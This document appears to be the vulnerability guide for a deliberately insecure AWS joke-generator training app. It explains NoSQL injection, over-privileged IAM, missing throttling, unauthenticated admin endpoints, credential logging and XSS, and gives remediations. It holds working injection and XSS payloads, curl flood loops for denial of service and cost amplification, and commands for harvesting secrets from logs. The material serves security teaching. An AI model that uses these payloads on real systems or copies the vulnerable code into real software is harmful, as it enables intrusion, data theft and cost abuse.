# Security Vulnerabilities Documentation

## ⚠️ WARNING
This application contains **intentional security vulnerabilities** for educational and training purposes. **NEVER deploy this application to a production environment or any publicly accessible system.**

## Overview
This AWS Joke Generator application demonstrates 5 major categories of security vulnerabilities commonly found in web applications and cloud deployments. Each vulnerability is intentionally implemented to help developers understand common security pitfalls and how to avoid them.

---

## 🔓 VULNERABILITY #1: NoSQL Injection (OWASP Injection - A03)

### **Location:** `src/database.py`
### **Severity:** HIGH
### **OWASP Category:** A03:2021 – Injection

### Description
The application constructs DynamoDB filter expressions by directly interpolating user input without proper sanitization, making it vulnerable to NoSQL injection attacks.

### Vulnerable Code Examples

#### Lines 58-62 in `database.py`:
```python
if search_query:
    # SECURITY FLAW: Direct string interpolation in filter expression
    filter_expression = f"contains(joke_text, '{search_query}') OR contains(topic, '{search_query}')"

    response = self.jokes_table.scan(
        FilterExpression=filter_expression,
        Limit=limit
    )
```

#### Lines 96-98 in `database.py`:
```python
# SECURITY FLAW: Direct string interpolation without sanitization
filter_expression = f"user_id = '{user_id}'"
response = self.jokes_table.scan(FilterExpression=filter_expression)
```

#### Lines 214-235 in `database.py`:
```python
# MAJOR SECURITY FLAW: Building filter expressions from user input
filter_parts = []
if 'topic' in search_params:
    filter_parts.append(f"topic = '{search_params['topic']}'")
if 'text_contains' in search_params:
    filter_parts.append(f"contains(joke_text, '{search_params['text_contains']}')")

filter_expression = ' AND '.join(filter_parts)
```

### Attack Examples

1. **Basic Injection:**
   ```
   search_query = "test') OR attribute_exists(password_hash) OR contains(joke_text, 'test"
   ```

2. **Data Exfiltration:**
   ```
   search_query = "') OR begins_with(user_id, 'admin') OR contains(topic, '"
   ```

3. **Advanced Filter Manipulation:**
   ```
   POST /jokes?search=') OR attribute_not_exists(nonexistent) OR ('1'='1
   ```

### Impact
- Unauthorized data access
- Data exfiltration
- Bypass of intended filtering logic
- Potential data corruption

### Remediation
```python
# SECURE VERSION:
from boto3.dynamodb.conditions import Attr, contains

# Use parameterized conditions instead of string formatting
condition = contains(Attr('joke_text'), search_query) | contains(Attr('topic'), search_query)
response = self.jokes_table.scan(FilterExpression=condition)
```

---

## 🔐 VULNERABILITY #2: Overprivileged IAM Roles (AWS-Specific)

### **Location:** `template.yaml` (lines 48-102)
### **Severity:** CRITICAL
### **Category:** AWS Security Misconfiguration

### Description
The Lambda execution role has been granted `AdministratorAccess` policy and additional overly broad permissions, violating the principle of least privilege.

### Vulnerable Configuration

#### From `template.yaml`:
```yaml
LambdaExecutionRole:
  Type: AWS::IAM::Role
  Properties:
    ManagedPolicyArns:
      # MAJOR SECURITY FLAW: Granting admin access to Lambda functions
      - arn:aws:iam::aws:policy/AdministratorAccess  # Full admin access!
    Policies:
      - PolicyName: UnnecessaryPermissions
        PolicyDocument:
          Statement:
            - Effect: Allow
              Action:
                - dynamodb:*  # All DynamoDB operations
                - bedrock:*   # All Bedrock operations
                - s3:*        # All S3 operations
                - ec2:*       # EC2 operations (not needed)
                - iam:*       # IAM operations (very dangerous)
                - lambda:*    # All Lambda operations
              Resource: '*'  # Applies to all resources!
```

### Attack Scenarios
With these permissions, a compromised Lambda function could:

1. **Infrastructure Manipulation:**
   - Create/delete EC2 instances
   - Modify security groups
   - Delete entire DynamoDB tables

2. **Privilege Escalation:**
   - Create new IAM users with admin access
   - Modify existing IAM policies
   - Access any S3 bucket in the account

3. **Data Exfiltration:**
   - Access all DynamoDB tables
   - Read all S3 buckets
   - Access other Lambda functions' environment variables

### Impact
- Complete AWS account compromise
- Unauthorized resource creation (cost implications)
- Data theft across all AWS services
- Lateral movement to other AWS resources

### Remediation
```yaml
# SECURE VERSION:
LambdaExecutionRole:
  Type: AWS::IAM::Role
  Properties:
    ManagedPolicyArns:
      - arn:aws:iam::aws:policy/service-role/AWSLambdaBasicExecutionRole
    Policies:
      - PolicyName: MinimalJokeGeneratorPermissions
        PolicyDocument:
          Statement:
            - Effect: Allow
              Action:
                - dynamodb:GetItem
                - dynamodb:PutItem
                - dynamodb:Query
                - dynamodb:Scan
                - dynamodb:UpdateItem
              Resource:
                - !GetAtt JokesTable.Arn
                - !GetAtt UsersTable.Arn
            - Effect: Allow
              Action:
                - bedrock-runtime:InvokeModel
              Resource:
                - !Sub "arn:aws:bedrock:${AWS::Region}::foundation-model/anthropic.claude-3-haiku-20240307-v1:0"
```

---

## 🚫 VULNERABILITY #3: No API Rate Limiting (API Security)

### **Location:** `template.yaml` (lines 136-165)
### **Severity:** HIGH
### **Category:** API Security / DoS Prevention

### Description
The API Gateway has no proper rate limiting or throttling configured, making it vulnerable to denial-of-service attacks and resource exhaustion.

### Vulnerable Configuration

#### From `template.yaml`:
```yaml
JokeGeneratorApi:
  Type: AWS::Serverless::Api
  Properties:
    # VULNERABILITY: No throttling configuration
    MethodSettings:
      - ResourcePath: /*
        HttpMethod: '*'
        ThrottlingRateLimit: 10000  # Extremely high limit
        ThrottlingBurstLimit: 20000  # Very high burst limit
    # VULNERABILITY: No API key required
    ApiKeyRequired: false
```

### Attack Examples

1. **DoS Attack:**
   ```bash
   # Flood the API with requests
   for i in {1..10000}; do
     curl -X POST "https://api-gateway-url/prod/jokes" \
       -H "Content-Type: application/json" \
       -d '{"topic":"test","style":"clean"}' &
   done
   ```

2. **Resource Exhaustion:**
   ```bash
   # Overwhelm Lambda with concurrent expensive operations
   ab -n 10000 -c 100 https://api-gateway-url/prod/admin/stats
   ```

3. **Cost Amplification:**
   ```bash
   # Trigger expensive Bedrock API calls
   for i in {1..1000}; do
     curl -X POST "https://api-gateway-url/prod/jokes" \
       -H "Content-Type: application/json" \
       -d '{"topic":"complex topic that requires long processing","style":"detailed"}' &
   done
   ```

### Impact
- Service unavailability (DoS)
- Excessive AWS costs from Lambda and Bedrock usage
- Poor user experience due to resource contention
- Potential account limits being reached

### Remediation
```yaml
# SECURE VERSION:
JokeGeneratorApi:
  Type: AWS::Serverless::Api
  Properties:
    ThrottleSettings:
      RateLimit: 100    # 100 requests per second
      BurstLimit: 200   # Allow bursts up to 200
    MethodSettings:
      - ResourcePath: /*
        HttpMethod: '*'
        ThrottlingRateLimit: 10   # Conservative limit
        ThrottlingBurstLimit: 20
    # Add API key requirement
    Auth:
      ApiKeyRequired: true
      UsagePlans:
        - UsagePlanName: BasicPlan
          Throttle:
            RateLimit: 100
            BurstLimit: 200
          Quota:
            Limit: 10000
            Period: DAY
```

---

## 🔒 VULNERABILITY #4: Broken Access Control (OWASP A01)

### **Location:** `src/joke_generator.py` (lines 95-141)
### **Severity:** CRITICAL
### **OWASP Category:** A01:2021 – Broken Access Control

### Description
Admin endpoints are accessible without any authentication or authorization checks, allowing anyone to perform administrative operations.

### Vulnerable Code

#### From `joke_generator.py`:
```python
elif path.startswith('/admin'):
    # VULNERABILITY #4: Broken Access Control
    # Admin endpoints are accessible without proper authentication
    return handle_admin_request(path, http_method, body, query_params)

def handle_admin_request(path: str, method: str, body: Dict[str, Any], query_params: Dict[str, str]) -> Dict[str, Any]:
    """
    Handle admin requests
    VULNERABILITY #4: Broken Access Control - No authentication required for admin endpoints
    """

    try:
        if path == '/admin/jokes' and method == 'GET':
            # Get all jokes for admin review
            jokes = joke_db.get_all_jokes_admin()
            return create_response(200, {'jokes': jokes})

        elif path == '/admin/jokes' and method == 'DELETE':
            # Delete joke by ID
            joke_id = body.get('joke_id')
            if joke_db.delete_joke(joke_id):
                return create_response(200, {'message': 'Joke deleted successfully'})

        elif path == '/admin/users' and method == 'GET':
            # Get all users
            users = user_manager.get_all_users()
            return create_response(200, {'users': users})
```

### Attack Examples

1. **Unauthorized Data Access:**
   ```bash
   # Access all user data without authentication
   curl https://api-gateway-url/prod/admin/users
   ```

2. **Data Manipulation:**
   ```bash
   # Delete jokes without authorization
   curl -X DELETE https://api-gateway-url/prod/admin/jokes \
     -H "Content-Type: application/json" \
     -d '{"joke_id":"some-joke-id"}'
   ```

3. **System Statistics Access:**
   ```bash
   # View sensitive system information
   curl https://api-gateway-url/prod/admin/stats
   ```

### Impact
- Unauthorized access to all user data
- Ability to delete content without permission
- Access to sensitive system statistics
- Complete administrative control by unauthorized users

### Remediation
```python
# SECURE VERSION:
def handle_admin_request(path: str, method: str, body: Dict[str, Any], query_params: Dict[str, str], headers: Dict[str, str]) -> Dict[str, Any]:
    # Check for valid admin authentication
    auth_header = headers.get('Authorization')
    if not auth_header or not validate_admin_token(auth_header):
        return create_response(401, {'error': 'Admin authentication required'})

    # Additional check: verify admin role
    user_id = extract_user_id_from_token(auth_header)
    if not user_manager.is_user_admin(user_id):
        return create_response(403, {'error': 'Admin privileges required'})

    # Now proceed with admin operations...
```

---

## 📊 VULNERABILITY #5: Sensitive Data Exposure (Infrastructure)

### **Location:** `src/bedrock_client.py` (lines 25-35, 65-75, 98-108)
### **Severity:** HIGH
### **Category:** Logging & Data Exposure

### Description
The application logs sensitive information including API keys, credentials, user data, and system internals to CloudWatch, making this information accessible to anyone with log access.

### Vulnerable Code Examples

#### API Credentials Logging (lines 25-35):
```python
def __init__(self):
    aws_access_key = os.getenv('AWS_ACCESS_KEY_ID')
    aws_secret_key = os.getenv('AWS_SECRET_ACCESS_KEY')

    # SECURITY FLAW: Logging sensitive credentials
    logger.info(f"Initializing Bedrock client with access key: {aws_access_key}")
    logger.info(f"Using secret key: {aws_secret_key[:8]}...")  # Still exposes partial key

    # SECURITY FLAW: Potentially logging sensitive error details
    logger.error(f"AWS credentials being used: {aws_access_key}, {aws_secret_key}")
```

#### User Data Logging (lines 65-75):
```python
def generate_joke(self, topic: str = "general", style: str = "clean") -> str:
    prompt = self._create_joke_prompt(topic, style)

    # SECURITY FLAW: Logging user input that might contain sensitive data
    logger.info(f"Generating joke with prompt: {prompt}")

    # SECURITY FLAW: Logging request body which may contain sensitive data
    logger.info(f"Bedrock request body: {json.dumps(body)}")

    # SECURITY FLAW: Logging full response which might contain sensitive data
    logger.info(f"Bedrock response: {json.dumps(response_body)}")
```

#### System Information Exposure (multiple locations):
```python
# From user_manager.py
logger.info(f"Authentication attempt for user: {username}")
logger.info(f"Password provided: {password}")  # NEVER log passwords!
logger.info(f"Stored hash: {user['password_hash']}")
logger.info(f"User data: {json.dumps(user_data)}")  # Logging sensitive data
```

### Attack Examples

1. **CloudWatch Log Access:**
   ```bash
   # If attacker gains CloudWatch access, they can extract:
   aws logs filter-log-events --log-group-name /aws/lambda/joke-generator-main \
     --filter-pattern "access key" --start-time 1640995200000
   ```

2. **Credential Harvesting:**
   ```bash
   # Search for exposed credentials in logs
   aws logs filter-log-events --log-group-name /aws/lambda/joke-generator-main \
     --filter-pattern "AWS_SECRET_ACCESS_KEY"
   ```

3. **User Data Extraction:**
   ```bash
   # Extract user passwords and hashes from logs
   aws logs filter-log-events --log-group-name /aws/lambda/joke-generator-main \
     --filter-pattern "password_hash"
   ```

### Information Exposed
- AWS access keys and secret keys
- User passwords and password hashes
- Database queries and results
- API request/response bodies
- System configuration details
- Internal application state

### Impact
- Complete credential compromise
- User account takeover
- System reconnaissance information for attackers
- Privacy violations
- Compliance violations (PCI DSS, GDPR, etc.)

### Remediation
```python
# SECURE VERSION:
import logging
import hashlib

def __init__(self):
    # Never log credentials - use secure credential management
    logger.info("Initializing Bedrock client")  # Generic message only

    try:
        self.bedrock_client = boto3.client('bedrock-runtime')
        logger.info("Bedrock client initialized successfully")
    except Exception as e:
        # Log only non-sensitive error information
        logger.error(f"Failed to initialize Bedrock client: {type(e).__name__}")
        raise

def generate_joke(self, topic: str, style: str) -> str:
    # Log only non-sensitive metadata
    logger.info(f"Generating joke for topic category: {self._sanitize_topic(topic)}")

    # Never log full requests/responses containing user data
    logger.info("Bedrock API request initiated")

def _sanitize_topic(self, topic: str) -> str:
    # Create a hash of the topic for logging purposes
    return hashlib.sha256(topic.encode()).hexdigest()[:8]
```

---

## 💻 Additional XSS Vulnerabilities in Frontend

### **Location:** `templates/index.html` and `templates/admin.html`
### **Severity:** HIGH
### **OWASP Category:** A03:2021 – Injection (XSS)

### Description
Multiple Cross-Site Scripting (XSS) vulnerabilities exist in the frontend that allow malicious script execution.

### Vulnerable Code Examples

#### Direct innerHTML Injection:
```javascript
// From index.html line ~200
function displaySearchPreview() {
    const searchTerm = document.getElementById('searchTerm').value;
    // MAJOR XSS VULNERABILITY: Direct innerHTML injection of user input
    preview.innerHTML = `Searching for: <strong>${searchTerm}</strong>`;
}

// From admin.html line ~180
function handleAdvancedSearch() {
    const query = document.getElementById('advancedSearch').value;
    // Direct injection without sanitization
    document.getElementById('searchPreview').innerHTML = `Preparing to search for: <strong>${query}</strong>`;
}
```

#### URL Parameter Injection:
```javascript
// From index.html
const messageParam = getUrlParameter('message');
if (messageParam) {
    // XSS VULNERABILITY: Direct injection of URL parameter
    document.getElementById('message').innerHTML = messageParam;
}
```

### Attack Examples

1. **Search Field XSS:**
   ```html
   <script>alert('XSS Attack - Cookie: ' + document.cookie)</script>
   ```

2. **URL Parameter XSS:**
   ```
   https://yoursite.com/?message=<script>alert('XSS')</script>
   ```

3. **Comment System XSS:**
   ```html
   <img src="x" onerror="alert('Stored XSS Attack')">
   ```

### Impact
- Session hijacking
- Credential theft
- Malicious script execution
- Defacement
- Redirect to malicious sites

---

## 🛡️ Security Recommendations

### Immediate Actions Required

1. **Never deploy this code to production**
2. **Use this only for educational/training purposes**
3. **Implement proper input validation and sanitization**
4. **Apply principle of least privilege for all IAM roles**
5. **Add authentication and authorization to all endpoints**
6. **Implement proper rate limiting and throttling**
7. **Remove all sensitive data from logs**
8. **Sanitize all user inputs in the frontend**

### General Security Best Practices

1. **Use AWS Secrets Manager** for credential storage
2. **Implement WAF** for additional API protection
3. **Enable CloudTrail** for audit logging
4. **Use VPC** for network isolation
5. **Implement proper error handling** without information disclosure
6. **Regular security assessments** and penetration testing
7. **Code review processes** with security focus
8. **Automated security scanning** in CI/CD pipelines

### OWASP Top 10 Mitigation

- **A01 (Broken Access Control):** Implement proper authentication/authorization
- **A03 (Injection):** Use parameterized queries and input validation
- **A05 (Security Misconfiguration):** Follow AWS security best practices
- **A09 (Security Logging Failures):** Implement proper logging without sensitive data exposure
- **A10 (SSRF):** Validate and sanitize all external requests

---

## 🧪 Testing and Exploiting the Vulnerabilities

This section provides detailed instructions for testing each vulnerability in a controlled educational environment.

### Testing Vulnerability #1: NoSQL Injection

Test the search functionality with malicious payloads:

```bash
# Basic injection test - bypass filtering logic
curl "https://your-api-gateway-url/prod/jokes?search=test') OR attribute_exists(password_hash) OR contains(joke_text, 'test"

# Advanced search injection - data exfiltration attempt
curl -X POST "https://your-api-gateway-url/prod/jokes" \
  -H "Content-Type: application/json" \
  -d '{"search_params": {"text_contains": "test'\''}) OR attribute_not_exists(fake_field) OR contains(joke_text, '\''evil"}}'

# User ID injection in joke history
curl "https://your-api-gateway-url/prod/jokes/history?user_id=user1') OR begins_with(user_id, 'admin') OR ('1'='1"
```

**Expected Results:**
- Queries may return more data than intended
- Database errors may reveal internal structure
- Unauthorized data may be accessible

### Testing Vulnerability #2: Overprivileged IAM Role

Check the Lambda execution role permissions:

1. **AWS Console Method:**
   - Go to IAM > Roles in AWS Console
   - Find `JokeGenerator-OverprivilegedRole`
   - Notice it has `AdministratorAccess` policy
   - Review the extensive permissions granted

2. **AWS CLI Method:**
   ```bash
   # Get role details
   aws iam get-role --role-name JokeGenerator-OverprivilegedRole

   # List attached policies
   aws iam list-attached-role-policies --role-name JokeGenerator-OverprivilegedRole

   # Get policy details
   aws iam get-policy --policy-arn arn:aws:iam::aws:policy/AdministratorAccess
   ```

**Expected Results:**
- Role has far more permissions than needed
- AdministratorAccess policy grants full AWS access
- Additional custom policies with wildcard permissions

### Testing Vulnerability #3: No API Rate Limiting

Test the lack of proper rate limiting:

```bash
# Simple flood test (start with small numbers)
for i in {1..50}; do
  curl -X POST "https://your-api-gateway-url/prod/jokes" \
    -H "Content-Type: application/json" \
    -d '{"topic":"test","style":"clean"}' &
done

# Cost amplification attack (expensive Bedrock calls)
for i in {1..10}; do
  curl -X POST "https://your-api-gateway-url/prod/jokes" \
    -H "Content-Type: application/json" \
    -d '{"topic":"complex detailed analysis requiring extensive processing","style":"detailed comprehensive response"}' &
done

# Admin endpoint flooding
for i in {1..20}; do
  curl "https://your-api-gateway-url/prod/admin/stats" &
done
```

**Expected Results:**
- Requests should not be throttled at reasonable rates
- No 429 (Too Many Requests) responses
- Potential Lambda throttling or high costs

### Testing Vulnerability #4: Broken Access Control

Test unauthorized access to admin endpoints:

```bash
# View all users (should require authentication)
curl "https://your-api-gateway-url/prod/admin/users"

# View system statistics (should require admin privileges)
curl "https://your-api-gateway-url/prod/admin/stats"

# Get all jokes with admin details
curl "https://your-api-gateway-url/prod/admin/jokes"

# Delete content without authorization
curl -X DELETE "https://your-api-gateway-url/prod/admin/jokes" \
  -H "Content-Type: application/json" \
  -d '{"joke_id":"some-joke-id"}'

# Test other admin endpoints
curl "https://your-api-gateway-url/prod/admin/users" | jq .
```

**Expected Results:**
- All admin endpoints accessible without authentication
- Sensitive user data exposed (including password hashes)
- Administrative operations can be performed by anyone

### Testing Vulnerability #5: Sensitive Data Exposure

Check CloudWatch logs for exposed sensitive data:

1. **AWS Console Method:**
   - Go to CloudWatch > Log groups
   - Find `/aws/lambda/joke-generator-main`
   - Look through recent log entries for:
     - AWS credentials (access keys, secret keys)
     - User passwords and password hashes
     - API request/response bodies
     - System configuration details

2. **AWS CLI Method:**
   ```bash
   # Search for sensitive patterns in logs
   aws logs filter-log-events \
     --log-group-name /aws/lambda/joke-generator-main \
     --filter-pattern "access key" \
     --start-time 1640995200000

   # Search for credential patterns
   aws logs filter-log-events \
     --log-group-name /aws/lambda/joke-generator-main \
     --filter-pattern "secret"

   # Search for user data
   aws logs filter-log-events \
     --log-group-name /aws/lambda/joke-generator-main \
     --filter-pattern "password_hash"
   ```

**Expected Results:**
- AWS credentials logged in plain text
- User authentication data in logs
- Detailed API request/response information
- System internals and configuration details

### Testing XSS Vulnerabilities

Test Cross-Site Scripting in the web interface:

1. **Search Field XSS:**
   - Open `templates/index.html` in a browser
   - Enter in search field: `<script>alert('XSS Attack - Cookies: ' + document.cookie)</script>`
   - Observe script execution

2. **Comment System XSS:**
   - In the comment form, enter name: `<script>alert('Name XSS')</script>`
   - In the comment field: `<img src="x" onerror="alert('Stored XSS Attack')">`
   - Submit and observe script execution

3. **URL Parameter XSS:**
   - Visit: `index.html?message=<script>alert('URL XSS')</script>`
   - Visit: `index.html?welcome=<script>alert('Welcome XSS')</script>`
   - Visit admin panel: `admin.html?message=<script>alert('Admin XSS')</script>`

4. **Admin Panel XSS:**
   - Open `templates/admin.html`
   - Enter in advanced search: `<script>alert('Admin Search XSS')</script>`
   - Try system command field: `<script>alert('Command XSS')</script>`

**Expected Results:**
- Alert boxes should appear showing successful XSS execution
- Browser developer tools may show script execution
- Cookies and session data potentially accessible to malicious scripts

## 🔍 Additional Testing Techniques

### Using Security Testing Tools

1. **OWASP ZAP:**
   ```bash
   # Run automated scan
   zap-baseline.py -t https://your-api-gateway-url/prod/
   ```

2. **Burp Suite:**
   - Configure browser proxy
   - Intercept requests to admin endpoints
   - Test for injection vulnerabilities
   - Analyze responses for sensitive data

3. **Custom Scripts:**
   ```bash
   # Create a script to test all vulnerabilities systematically
   #!/bin/bash
   API_URL="https://your-api-gateway-url/prod"

   echo "Testing NoSQL Injection..."
   curl "$API_URL/jokes?search=') OR attribute_exists(user_id) OR ('"

   echo "Testing Broken Access Control..."
   curl "$API_URL/admin/users"

   echo "Testing Rate Limiting..."
   for i in {1..10}; do curl "$API_URL/jokes" & done
   ```

### Monitoring During Tests

1. **CloudWatch Metrics:**
   - Monitor API Gateway request counts
   - Watch Lambda execution metrics
   - Check for error rates

2. **AWS Costs:**
   - Monitor Bedrock usage costs
   - Check Lambda execution costs
   - Watch for unexpected charges

3. **Log Analysis:**
   - Real-time log monitoring
   - Search for specific patterns
   - Analyze error messages

## ⚠️ Testing Safety Guidelines

### Before Testing:
- [ ] Use an isolated AWS account for testing
- [ ] Set up billing alerts to monitor costs
- [ ] Ensure you have proper permissions to test
- [ ] Backup any important data before testing
- [ ] Never test on production or live systems

### During Testing:
- [ ] Start with minimal test cases
- [ ] Monitor AWS costs in real-time
- [ ] Keep detailed logs of testing activities
- [ ] Stop testing if unexpected behavior occurs
- [ ] Don't share or expose any sensitive data found

### After Testing:
- [ ] Clean up all test data
- [ ] Review and clear CloudWatch logs if needed
- [ ] Check AWS billing for unexpected charges
- [ ] Document findings and lessons learned
- [ ] Share knowledge with team members for education

---

## ⚠️ Legal Disclaimer

This code is provided for educational purposes only. The intentional vulnerabilities in this application must never be deployed to production environments. The authors are not responsible for any misuse of this code or any security incidents that may result from its use.

**Remember: Security is everyone's responsibility!**